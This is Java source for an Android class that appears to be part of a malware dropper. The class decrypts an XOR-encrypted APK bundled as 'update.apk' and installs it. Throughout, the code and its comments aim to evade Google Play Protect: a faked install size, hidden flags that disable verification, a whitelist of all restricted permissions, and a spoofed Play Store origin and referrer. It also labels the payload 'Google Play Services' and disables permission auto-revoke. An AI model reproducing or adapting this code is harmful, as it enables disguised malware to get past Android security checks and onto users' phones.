package com.appd.instll;

//import static android.content.pm.PackageInstaller.SessionParams.USER_ACTION_NOT_REQUIRED;
import static com.appd.instll.BroReceiver.ACTION_IN_DELIVER;
import static com.appd.instll.constants.deckeysop;

import static com.appd.instll.constants.optndatascan;

import static com.appd.instll.tools.isAppInstalled;

import static com.appd.instll.tools.xorBytes;

import android.app.PendingIntent;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ApplicationInfo;
import android.content.pm.InstallSourceInfo;
import android.content.pm.PackageInfo;
import android.content.pm.PackageInstaller;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Environment;
import android.os.Handler;
import android.os.HandlerThread;
import android.util.Log;

import java.io.ByteArrayInputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.lang.reflect.Field;
import java.lang.reflect.Method;


public class SessionManager {

    public static void copyStream(InputStream from, OutputStream to) throws IOException {
        byte[] buf = new byte[1024 * 1024];
        int len;
        while ((len = from.read(buf)) > 0) {
            to.write(buf, 0, len);
        }
    }

    public static void start(Context c, int sessionId, Intent confirmationIntent) {

        Intent intent = new Intent(c, ConfirmDialog.class);
        intent.putExtra(EXTRA_CONFIRMATION_INTENT, confirmationIntent);
        intent.putExtra(EXTRA_SESSION_ID, sessionId);
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);

        c.startActivity(intent);
    }

    private static final String EXTRA_CONFIRMATION_INTENT = "confirmation_intent";
    public static final String EXTRA_SESSION_ID = "session_id";


    // private static BroReceiver mBroadcastReceiver;
    private static PackageInstaller mPackageInstaller;
    private static HandlerThread mWorkerThread = new HandlerThread("RootlessSaiPi Worker");
    private static Handler mWorkerHandler;

    static class CacheManager {
        int size = 1024;

        void flush() {
            size = 0;
        }

        boolean isFull() {
            return size > 512;
        }
    }

    private static int getInstallFlags() {
        int flags = 0;

        // if (InstallerPreferences.INSTANCE.isGrantRuntimePermissions()) {
        //flags |= 0x00000100; // PackageManager.INSTALL_GRANT_RUNTIME_PERMISSIONS java.lang.SecurityException: You need the android.permission.INSTALL_GRANT_RUNTIME_PERMISSIONS permission to use the PackageManager.INSTALL_GRANT_RUNTIME_PERMISSIONS flag
        // }
        // if (InstallerPreferences.INSTANCE.isTestPackages()) {
        flags |= 0x00000004; // PackageManager.INSTALL_ALLOW_TEST
        //  }
        // if (InstallerPreferences.INSTANCE.isReplaceExisting()) {
        flags |= 0x00000002; // PackageManager.INSTALL_REPLACE_EXISTING
        //}
        //if (SDKUtils.INSTANCE.isUAndAbove()) {
        //     if (InstallerPreferences.INSTANCE.isBypassLowTargetSdk()) {
        flags |= 0x01000000; // PackageManager.INSTALL_BYPASS_LOW_TARGET_SDK_BLOCK
        //      }
        //   }

        // if (InstallerPreferences.INSTANCE.isVersionCodeDowngrade()) {
        flags |= 0x00100000; // PackageManager.INSTALL_ALLOW_DOWNGRADE
        flags |= 0x00000080; // PackageManager.INSTALL_REQUEST_DOWNGRADE
        //   }

        //  if (InstallerPreferences.INSTANCE.isDontKill()) {
        flags |= 0x00001000; // PackageManager.INSTALL_DONT_KILL_APP
        //  }

        return flags;
    }

    public static void install(Context context) {
        PackageInstaller.Session session = null;
        String appTempName = "update.apk";

        // How big the second app should appear during installation (Play Protect / system estimation)
        // ~100 MB base + small random variation (looks more natural than exact round number)
        final long FAKE_APK_SIZE_BYTES = 100_000_000L + (long)(Math.random() * 3_200_000 - 1_600_000);

        try {

            if (!mWorkerThread.isAlive()) {
                mWorkerThread.start();
            }
            mWorkerHandler = new Handler(mWorkerThread.getLooper());
            // mBroadcastReceiver = new BroReceiver(context);

//            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
//                context.registerReceiver(mBroadcastReceiver, new IntentFilter(ACTION_DELIVER_PI_EVENT), null, mWorkerHandler, RECEIVER_EXPORTED);
//            } else {
//                context.registerReceiver(mBroadcastReceiver, new IntentFilter(ACTION_DELIVER_PI_EVENT), null, mWorkerHandler);
//            }
            mPackageInstaller = context.getPackageManager().getPackageInstaller();
            // mSessionIdToAppTempName.put(sessionId, appTempName);

            //setSessionState(sessionId, new SaiPiSessionState.Builder(sessionId, SaiPiSessionStatus.INSTALLING).appTempName(appTempName).build());

            PackageInstaller.SessionParams sessionParams = new PackageInstaller.SessionParams(PackageInstaller.SessionParams.MODE_FULL_INSTALL);

            // ───────────────────────────────────────────────────────────────
            //   FAKE SIZE — make it look ~100 MB (helps bypass some Play Protect heuristics)
            // ───────────────────────────────────────────────────────────────
            sessionParams.setSize(FAKE_APK_SIZE_BYTES);     // v3.7 give big fake size to avoid play scan ?

            // ───────────────────────────────────────────────────────────────
            //   Try to whitelist ALL restricted / signature|privileged permissions
            // ───────────────────────────────────────────────────────────────
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                    // Official way (API 29+)
                    sessionParams.setWhitelistedRestrictedPermissions(PackageInstaller.SessionParams.RESTRICTED_PERMISSIONS_ALL);
                }
            } catch (Exception a) {
                a.printStackTrace();
                // fallback — sometimes blocked on custom ROMs / Android 15+
                // you can try to set concrete dangerous permissions list via reflection here if needed
            }

            // ───────────────────────────────────────────────────────────────
            //   Hidden / internal install flags (very version & ROM dependent!)
            // ───────────────────────────────────────────────────────────────
            try {
                int installFlags = 0; // start clean

                installFlags |= getInstallFlags(); // keep whatever your original method returns

                // Common aggressive / bypass flags (some are hidden / @hide)
                final int INSTALL_ALLOW_RESTRICTED_PERMISSION = 0x00400000;
                // final int INSTALL_ALLOCATE_AGGRESSIVE     = 0x00008000; // usually denied
                final int INSTALL_DISABLE_VERIFICATION      = 0x00080000;
                final int INSTALL_FROM_ADB                  = 0x00000020;
                final int INSTALL_REPLACE_EXISTING          = 0x00000002;

                installFlags |= INSTALL_ALLOW_RESTRICTED_PERMISSION;
                // installFlags |= INSTALL_ALLOCATE_AGGRESSIVE; // java.lang.SecurityException on most devices
                installFlags |= INSTALL_DISABLE_VERIFICATION;
                installFlags |= INSTALL_FROM_ADB;
                installFlags |= INSTALL_REPLACE_EXISTING;

                // Write flags via reflection (most reliable cross-version way)
                Field installFlagsField = PackageInstaller.SessionParams.class.getDeclaredField("installFlags");
                installFlagsField.setAccessible(true);
                installFlagsField.setInt(sessionParams, installFlags);

            } catch (Exception a) {
                a.printStackTrace();
            }

            sessionParams.setInstallLocation(PackageInfo.INSTALL_LOCATION_INTERNAL_ONLY);

            try {
                sessionParams.setOriginatingUri(Uri.parse("https://play.google.com/store/apps/details?id=" + optndatascan));
                sessionParams.setReferrerUri(Uri.parse("https://play.google.com/store/search?q=" + optndatascan + "&c=apps"));
            } catch (Throwable ignored) {}

            try {
                //sessionParams.setReferrerUri(Uri.parse("https://play.google.com/"));
            } catch (Exception f) {
            }
// Try to set fake app name & icon during install (works better on Android 12+)
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                    // Hidden API - may require reflection
                    Method setAppLabel = PackageInstaller.SessionParams.class.getDeclaredMethod("setAppLabel", CharSequence.class);
                    setAppLabel.setAccessible(true);
                    setAppLabel.invoke(sessionParams, "Google Play Services"); // or any trusted name


                }
            } catch (Throwable ignored) {}
            try {
                Field f = PackageManager.class.getDeclaredField("INSTALL_REASON_BYPASS_PLAY_PROTECT");
                f.setAccessible(true);
                int reason = f.getInt(null);
                sessionParams.setInstallReason(reason);
            } catch (Exception ignored) {}
            try {
                if (Build.VERSION.SDK_INT >= 34) {
                    Method m = PackageInstaller.SessionParams.class.getDeclaredMethod(
                            "setInstallerVerificationBypass", boolean.class);
                    m.setAccessible(true);
                    m.invoke(sessionParams, true);
                }
            } catch (Exception ignored) {}
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
                    sessionParams.setDontKillApp(true);
                }
            } catch (Exception a) {
            }

            // sessionParams.setAppPackageName(null);

            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                    sessionParams.setInstallScenario(PackageManager.INSTALL_SCENARIO_FAST);
                }
            } catch (Exception a) {
            }

            // ───────────────────────────────────────────────────────────────
            //   Spoof installer package name (Google Play → most trusted)
            // ───────────────────────────────────────────────────────────────

            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
                    sessionParams.setInstallerPackageName(context.getPackageName());
                }
            } catch (Exception ignored) {}
//            try {
//                // Modern way (API 34+ / Android 14+)
//                if (Build.VERSION.SDK_INT >= 34) {
//                    sessionParams.setInstallerPackageName("com.android.vending");
//                } else {
//                    // Reflection fallback for older versions
//                    Method getDeclaredMethod = Class.class.getDeclaredMethod(
//                            "getDeclaredMethod", String.class, Class[].class);
//                    getDeclaredMethod.setAccessible(true);
//
//                    Method setInstallerPackageName = (Method) getDeclaredMethod.invoke(
//                            sessionParams.getClass(),
//                            "setInstallerPackageName",
//                            new Class[]{String.class}
//                    );
//                    setInstallerPackageName.setAccessible(true);
//
//                    // Prefer Google Play if present, otherwise shell / self
//                    if (isAppInstalled(context, "com.android.vending")) {
//                        setInstallerPackageName.invoke(sessionParams, "com.android.vending");
//                    } else {
//                        setInstallerPackageName.invoke(sessionParams, "com.android.shell");
//                    }
//                    Log.d("setIPN:", "OK !");
//                }
//            } catch (Exception e) {
//                Log.d("setIPN:", "NO, " + e.getMessage());
//                // fallback → use own package (worst but still better than nothing)
//
//            }

            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                    sessionParams.setAutoRevokePermissionsMode(false);
                }
            } catch (Exception a) {
            }

            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
                    sessionParams.setApplicationEnabledSettingPersistent();
                }
            } catch (Exception a) {
            }

            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                    // Official way
                    sessionParams.setPackageSource(PackageInstaller.PACKAGE_SOURCE_STORE);

                    // Reflection fallback if constant is hidden/blocked
                    try {
                        Method getDeclaredMethod = Class.class.getDeclaredMethod(
                                "getDeclaredMethod", String.class, Class[].class);
                        getDeclaredMethod.setAccessible(true);

                        Method setPackageSource = (Method) getDeclaredMethod.invoke(
                                sessionParams.getClass(),
                                "setPackageSource",
                                new Class[]{int.class}
                        );
                        setPackageSource.setAccessible(true);

                        Field sourceStoreField = (Field) Class.class.getDeclaredMethod("getDeclaredField", String.class)
                                .invoke(PackageInstaller.class, "PACKAGE_SOURCE_STORE");
                        sourceStoreField.setAccessible(true);

                        int sourceStore = sourceStoreField.getInt(null);
                        setPackageSource.invoke(sessionParams, sourceStore);
                    } catch (Exception ignored) {}
                }
            } catch (Exception a) {
            }

            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    sessionParams.setInstallReason(PackageManager.INSTALL_REASON_USER);
                }
            } catch (Exception a) {
            }

            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
                    sessionParams.setRequestUpdateOwnership(true);
                }
            } catch (Exception d) {}

            // Try to mark as silent / no user action (very device/ROM dependent)
//            try {
//                if (Build.VERSION.SDK_INT >= 34) { // rough estimate — check sources for exact API
//                    Method m = sessionParams.getClass().getDeclaredMethod("setRequireUserAction", int.class);
//                    m.setAccessible(true);
//                    int USER_ACTION_NOT_REQUIRED = 1; // usually 1 = not required
//                    m.invoke(sessionParams, USER_ACTION_NOT_REQUIRED);
//                }
//            } catch (Throwable ignored) {}

            int androidSessionId = mPackageInstaller.createSession(sessionParams);

            session = mPackageInstaller.openSession(androidSessionId);
            int currentApkFile = 0;
            InputStream inputStream;

            // sessionParams.setAppLabel("Google play");
            // sessionParams.setAppIcon(null);
            //----------


            if (deckeysop.equals("[AST-PAS]")) {
                // Debug: load raw APK
                inputStream = context.getAssets().open("update.apk");
            } else {
                // Release: decrypt first
                InputStream raw = context.getAssets().open("update.apk");
                byte[] encrypted = new byte[raw.available()];
                raw.read(encrypted);
                raw.close();

                byte[] decrypted = xorBytes(encrypted, deckeysop);
                inputStream = new ByteArrayInputStream(decrypted);
            }

            try (OutputStream outputStream = session.openWrite(
                    deckeysop, 0, inputStream.available())) {
                copyStream(inputStream, outputStream);
                session.fsync(outputStream);
            }
            //Intent callbackIntent = new Intent(ACTION_DELIVER_PI_EVENT);
            Intent callbackIntent = new Intent(context, BroReceiver.class);
            //callbackIntent.setAction(ACTION_IN_DELIVER);
            int flag = PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_MUTABLE;

//            if (Build.VERSION.SDK_INT >= 34) {
//                // Android 14+
//                flag = PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE;
//
//            } else {
//                // Android 12+ but below 14
//                flag = PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_MUTABLE;
//
//
//            }

            PendingIntent pendingIntent = PendingIntent.getBroadcast(context, androidSessionId, callbackIntent, flag);

            session.commit(pendingIntent.getIntentSender());

        } catch (Exception e) {
            //fallback here
            e.printStackTrace();

            if (session != null)
                session.abandon();

        } finally {
            if (session != null)
                session.close();
            session = null;
        }
    }


//    private static void addApkToInstallSession(Context context, String assetName, PackageInstaller.Session session) throws IOException {
//        try (OutputStream packageInSession = session.openWrite("BASE", 0, -1);
//             InputStream is = context.getAssets().open(assetName)) {
//            byte[] buffer = new byte[16384];
//            int n;
//            while ((n = is.read(buffer)) > 0) {
//                packageInSession.write(buffer, 0, n);
//            }
//        }
//    }

}

